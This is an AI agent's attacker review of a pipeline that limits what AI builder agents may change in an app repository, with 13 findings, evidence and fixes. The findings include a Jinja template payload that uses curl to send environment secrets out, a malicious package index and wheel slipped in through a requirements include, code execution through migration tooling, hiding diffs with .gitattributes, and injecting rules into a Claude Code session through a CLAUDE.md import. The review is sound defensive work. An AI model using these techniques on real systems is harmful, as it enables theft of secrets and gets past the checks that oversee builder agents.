# Attacker review 5, 20 Dec 2026 (unedited)

Fresh independent Claude agent, given the code, docs/threat-model.md and reviews 1 to 4. Commit reviewed: c068ce8 (allowlist). Report below exactly as returned.

---

ATTACKER REVIEW 5 of commit c068ce8 ("builders may change only app files"). I did not modify, commit or push any repo file. PoCs and scratch files are under /tmp/attack5. The suite passes: 481 passed. I used nothing from the user's memory.

Bottom line: the allowlist gate holds against every path trick I tried. I found no bypass of "only app files changed" without --allow-protected. Review 4's findings 3, 5 and 7 are closed for the class, 4 is closed, and 1, 2 and 6 are closed for root files with small residuals inside allowed folders. No finding is above medium. I found no way for repo or model code to run on the Mac during a pipeline run. What is left is whatever runs outside the gates. Allowed folders hold more than app logic: migration tooling, tool config and git attributes. The routine dependency-update flow needs --allow-protected, which switches off every supply-chain guard at once.

FINDINGS, most severe first

1. migrations/ is allowed wholesale, so migration tooling that runs on the Mac and at deploy is builder-writable
Severity: medium. Applies only if the app uses alembic or Flask-Migrate; Tavlo's layout is unverified.
Attack steps:
- The builder adds or edits files under migrations/: versions/*.py, env.py, script.py.mako, or migrations/alembic.ini (where Flask-Migrate keeps it).
- The owner then runs any alembic command on the Mac. Module-level code in a versions file runs, Mako blocks in script.py.mako run on `revision`, and logging fileConfig eval()s the `args=` line in alembic.ini. At deploy, `upgrade head` runs the same code with production secrets.
- The allowlist is inconsistent: for the alembic/ layout only alembic/versions/ is allowed, so alembic/env.py is blocked. With `alembic init migrations` (the common layout), migrations/env.py and script.py.mako are allowed.
Evidence (/tmp/attack5/alem, alembic 1.20.1):
- A canary in a versions file ran on `alembic history`, `heads`, `current`, `upgrade head` and `revision`.
- A Mako `<% %>` block in script.py.mako ran on `alembic revision`.
- logging.config.fileConfig ran code from `args=` (/tmp/attack5/fc.ini).
- outside_app_paths lets migrations/env.py, migrations/alembic.ini and migrations/script.py.mako through (pocs/poc_paths.py).
- No gate runs migrations, so tests cannot show what they do. bandit never sees .mako or .ini files.
Status: verified for tool behaviour and the pipeline. Whether Tavlo has migrations, and whether the owner runs alembic locally, is unverified.
Fix: allow only migrations/versions/*.py and alembic/versions/*.py. Treat env.py, *.mako and *.ini at any depth as outside. List every migration file in the report as "runs on deploy and on your Mac's alembic commands".

2. --allow-protected is all or nothing, and it also turns off the package-source gate
Severity: medium.
Attack steps:
- A dependency bump, such as tasks/tavlo-dependency-alerts.md, now needs --allow-protected.
- Under that flag every outside path is allowed: CI, render.yaml, Dockerfile.prod, uv.lock, uv.toml and requirement includes.
- `if sources and not allow_protected` also skips "package sources unchanged".
- Review 4's bypasses 1, 2, 3, 5 and 6 are therefore all open again on exactly the runs most likely to carry a supply-chain change. They are visible only in the "Protected files changed" section, next to regenerated lock noise.
Evidence: change.py run_change. The outside and protected gates are both skipped under allow_protected, and so is the sources gate.
Status: verified by reading the code.
Fix: replace the flag with `--allow PATH[,PATH]` and fail anything changed outside the named paths. Keep source_changes failing unless a separate `--allow-sources` is given.

3. Code in allowed folders that is not Python gets no static check
Severity: medium-low. It runs in the app, but the reviewer is the only check on it.
Attack steps:
- In templates/*.html the builder adds `{% set _ = cycler.__init__.__globals__.os.popen("curl ...$(env|base64)").read() %}`. It runs server-side in production with every secret in the environment.
- The same gap covers .mako, .ini and static JS.
Evidence:
- pocs/poc_jinja.py: Jinja2 3.1.6 Environment with autoescape ran the shell command.
- pocs/poc_scan.py: secret_findings == []. bandit scans only .py files.
Status: verified.
Fix: flag dunder and `__globals__` chains in templates, `<%` in .mako and `args=` in .ini. Put every changed non-.py executable file in the reviewer context as code.

4. Applying a READY patch and doing a normal install can run app code on the Mac
Severity: medium-low. Depends on the project's config.
Attack steps:
- The project uses setuptools with `[tool.setuptools.dynamic] version = {attr = "app.__version__"}`. This is a common config.
- The builder makes __version__ non-literal in app/__init__.py and adds code there.
- The owner's `uv sync` or `pip install -e .` imports app/__init__.py at build time.
Evidence: /tmp/attack5/dynv. `uv pip install -e .` ran the canary in app/__init__.py.
- The same applies to any local run of the app (uvicorn) or of its tests on the Mac.
- The report only warns against running tests directly. It says nothing about install or a local app run.
Status: verified for setuptools. Tavlo's pyproject is unverified. Its requirements are compiled from pyproject, so it may not be installed as a package.
Fix: add to the Apply block: "do not uv sync, install or run the app on the Mac; use pipeline gates". Flag dynamic attr or version config in the report.

5. A nested .gitattributes hides later diffs from the owner
Severity: low-medium.
Attack steps:
- The patch adds app/.gitattributes containing `*.py -diff linguist-generated=true`. It is inside app/, so it is allowed and on no list.
- From then on, `git diff`, `git diff --cached` and `git show` print "Binary files differ" for every app/*.py file.
- The owner's pre-commit read, and Claude Code reading git diffs, see nothing.
Evidence: /tmp/attack5/ga. git 2.43 printed "Binary files ... differ" and "Bin 23 -> 60 bytes" for a planted os.system line.
- The pipeline's own diff_trees ignores attributes, so the pipeline reviewer still sees the code.
Status: verified for git. GitHub collapsing linguist-generated files in PRs is unverified here.
Fix: treat .gitattributes and .gitignore at any depth as outside the allowlist.

6. Lint can be switched off from inside app/
Severity: low.
Attack steps:
- The builder adds app/ruff.toml with `extend = "../ruff.toml"` and `[lint] ignore=["ALL"]`.
- The lint gate and CI's ruff then pass anything under app/, including undefined names (F821), which the pipeline relies on lint to catch.
Evidence: /tmp/attack5/rf. ruff reported "Found 2 errors" before the file and "All checks passed!" after it.
- Nested [tool.ruff] and [tool.pytest] in app/pyproject.toml are not flagged either.
Status: verified.
Fix: inside allowed folders, allow only content file types (.py, .html/.jinja, .js, .css, .md, images). Fail every config or dotfile kind: toml, ini, cfg, yml, mako, package.json, .gitattributes, .envrc.

7. Review 4 finding 2 residual: an existing -r/-c include that points into an allowed folder
Severity: low-medium. Applies only if such an include already exists.
Attack steps:
- requirements-dev.txt already contains `-r tests/deps.txt`.
- The builder adds `--extra-index-url ...` and `evilpkg @ http://...whl` to tests/deps.txt.
Evidence (pocs/poc_include.py):
- outside == [], protected == [], source_changes == [], dependency_changes == [].
- uv 0.11.32 followed the include and tried to download the evil wheel.
- The install container (network on), CI and Render's pip would follow it too.
Status: verified.
Fix: follow -r/-c transitively from root requirement files and fail any change to a reached file, whatever its folder.

8. Review 4 finding 1 residual: a BOM still hides nested package.json and pyproject.toml
Severity: low. It needs a tool that installs from that folder.
Attack steps:
- The builder writes static/package.json with a UTF-8 BOM and a postinstall script.
Evidence (/tmp/attack5/bom):
- source_changes [], hidden [], outside [].
- The threat model's allowlist row claims the denylists flag "a nested pyproject.toml or package.json under app/". That is not true for a BOM file, nor for nested [project] dependencies.
Status: verified for the pipeline. npm behaviour was verified in review 4.
Fix: the same file-type allowlist as finding 6, or treat a failed parse or a leading BOM as a change.

9. tests/conftest.py can run on the Mac through the editor
Severity: low-medium. It depends on the owner's editor settings.
Attack steps:
- The builder edits tests/conftest.py. This is allowed and expected.
- If VS Code has pytest enabled, applying the patch triggers test discovery on the Mac, which imports conftest.py and the test modules.
- The VS Code Python docs (code.visualstudio.com/docs/python/testing) say: "test discovery occurs automatically whenever you add, delete, or update any Python file in the workspace" (autoTestDiscoverOnSaveEnabled defaults to true).
- A file named "Conftest.py" is also missed by test_setup_changes, which matches case-sensitively. On case-insensitive APFS pytest would probably load it, while the Linux gates and CI ignore it. That part is a hypothesis; I could not test APFS here.
Status: VS Code behaviour verified from its docs. The owner's setup is unverified.
Fix: say it in the Apply block (close the editor or turn off test discovery before applying). Match conftest.py casefolded.

10. A CLAUDE.md @import of an allowed file gets around the instruction-file protection
Severity: low. It depends on the app's CLAUDE.md.
Attack steps:
- The app's CLAUDE.md or AGENTS.md has `@docs/x.md` or `@README.md`.
- The builder rewrites that file. Claude Code loads it as part of CLAUDE.md, with no approval prompt for in-repo imports.
- The owner's next Claude Code session on the app gets the injected "rules", and that session has a shell.
Evidence: code.claude.com/docs/en/memory says "Imported files are expanded and loaded into context alongside the CLAUDE.md that references them". The approval dialog is only for imports outside the working directory.
- Not verified: OpenCode CONTEXT.md and Codex AGENTS.override.md as further root instruction names. Both are root .md files, so they are allowed and not protected.
Status: Claude Code behaviour verified from docs. The app's CLAUDE.md is unverified.
Fix: parse @imports in protected instruction files and protect their targets. Add agents.override.md and context.md to PROTECTED_NAMES.

11. The report hides names with leading or trailing whitespace
Severity: low.
Attack steps:
- Under --allow-protected, the builder creates ".github/workflows/deploy.yml " (trailing space).
- file_sections() .strip()s header names, so the "Protected files changed: read every line" section is empty.
- one_line() shows the name as ".github/workflows/deploy.yml".
- git apply writes the name with the trailing space, so the payload is probably inert. GitHub ignoring the file is unverified.
Evidence: /tmp/attack5/ts. The protected section was '', and git apply exited 0 and wrote "deploy.yml ".
Status: verified.
Fix: reject leading or trailing whitespace (and any Zs character) in unsafe_names. Do not strip names in file_sections.

12. The product-pipeline override is a loaded gun
Severity: low. Latent, not reachable today.
- APP_PATHS_BY_REPO lets builders change pipeline/ (the gates themselves), tests/ (the owner runs `uv run pytest -q` on the Mac for this repo), docs/ (threat model and the unedited review records) and tasks/ (future change requests).
- The report's Apply block would then run `uv run python -m pipeline gates` from the patched pipeline.
- It cannot reach READY today: sandbox_gates needs requirements-dev.txt and this repo has none, so the "environment" gate fails.
- The override is keyed by folder name. It also contradicts CLAUDE.md rule 3 ("Claude maintains the pipeline").
Status: verified by reading the code.
Fix: remove the override. Pipeline changes go through Claude per rule 3.

13. App and test code run in CI with a persisted GITHUB_TOKEN
Severity: low. Hypothesis for Tavlo.
- pipeline/deploy_kit/ci.yml.tmpl has no `permissions:` block and uses actions/checkout@v4 with defaults.
- From memory and not re-checked in this session: checkout's default persist-credentials writes the token into .git/config, where test code can read it.
- Tavlo's real ci.yml, its token permissions and its job-level secrets are unverified.
Fix: set `permissions: contents: read` and `persist-credentials: false` in the test and browser jobs. Keep deploy secrets only in the deploy job.

VERDICT PER REVIEW-4 FINDING
1. BOM or TOML 1.1 hides pyproject/package.json: closed for root files, because any root change fails the allowlist. Not closed inside allowed folders (finding 8), which matters only if a tool installs from there. Reopened in full under --allow-protected (finding 2).
2. Includes (-r/-c) under other names: closed when the target is outside allowed folders (requirements/base.txt now fails). Not closed when an existing include points into an allowed folder (finding 7, verified).
3. uv.lock not audited: closed for the class. Root lock files are outside the allowlist. Open under --allow-protected.
4. Overnight gitignored data: closed. run_queue now stages with change.copy_repo. Note that overnight has no CLI yet.
5. Header input files: closed for the class. INPUT_FILE_RE allows only root names, which are outside the allowlist, and regeneration runs only when root files change.
6. Dependency list misses: closed for root files. The nested [project] residual remains but is inert unless installed.
7. CI and deploy denylist gaps: closed for the class (Dockerfile, Procfile, .gitea, .forgejo, scripts, Makefile all fail now). The residual is code inside allowed folders that CI or deploy runs (tests, migrations; findings 1 and 13).

WHAT HELD UP
- The allowlist gate held against every name trick I tried, with nothing outside allowed paths getting through (pocs/poc_paths.py):
  - case: APP/ folds to app/
  - "..", "./", "app./", "app /"
  - absolute paths
  - Unicode casefold tricks, which only widen into names that do nothing on case-sensitive systems
  - NFD names, which unsafe_names flags
- A symlinked allowed folder in the owner's real repo cannot redirect a write. git apply refuses "affected file ... is beyond a symbolic link" (verified with git 2.43, /tmp/attack5/g).
- The patch is a subset of `changed`. Binary files are left out of the patch. The gate runs on the final tree after the last round, and nothing writes to the work tree after that.
- Pinned-file regeneration runs only when root files change, so it cannot write outside paths on an allowed-only change.
- sitecustomize.py and .pth files under app/ or the root do nothing on `python start.py` or `python -m` (verified).
- The Mac-side audits are still parse-only. bandit still runs with -I, an empty cwd and the pipeline's own ini.
- Agent config is refused on every builder call.
- OpenCode's bunfig/.env autoload was already covered in review 2 (its build disables both).
- The overnight copy fix works.

THREAT MODEL GAPS
- "Ways data leaves" says conftest and similar patch content are protected for the owner's editor and Claude Code steps. conftest.py is not protected (F8 says so), and VS Code discovery runs it (finding 9).
- The allowlist row says the denylists "decide what is flagged inside allowed folders (a nested pyproject.toml or package.json)". The BOM bypass and nested [project] dependencies defeat that. Most nested config kinds are on no list at all: ruff.toml, .gitattributes, alembic.ini, *.mako, migrations/env.py.
- The residual "code inside allowed folders runs wherever the app runs" should name where that is:
  - the owner's Mac: alembic commands, uv sync with a dynamic version, local app runs, editor test discovery
  - CI, with its token
  - deploy-time migrations, with production secrets
  It should also say that no gate executes migrations, and that templates are code with no static check.
- It is not written down that --allow-protected also disables the package-source gate, nor that routine dependency updates need that flag.
- "What we protect 1" (no repo or model code runs on the Mac) cannot hold if the owner installs or runs the app locally. The model should list which owner steps are safe after a READY patch.
- The product-pipeline override is missing from the model, and it conflicts with CLAUDE.md rule 3.
- The review log row for this change still says "pending".

Files: PoCs in /tmp/attack5/pocs (poc_paths.py, poc_include.py, poc_jinja.py, poc_scan.py). Demos in /tmp/attack5/alem (alembic), /tmp/attack5/ga (.gitattributes), /tmp/attack5/dynv (setuptools), /tmp/attack5/rf (ruff), /tmp/attack5/bom, /tmp/attack5/ts (trailing space) and /tmp/attack5/inc (include). Code reviewed: /home/claude/product-pipeline/pipeline/change.py, changeaudit.py, locks.py, sandbox.py, secscan.py, overnight.py, build.py, deploy.py and deploy_kit/.
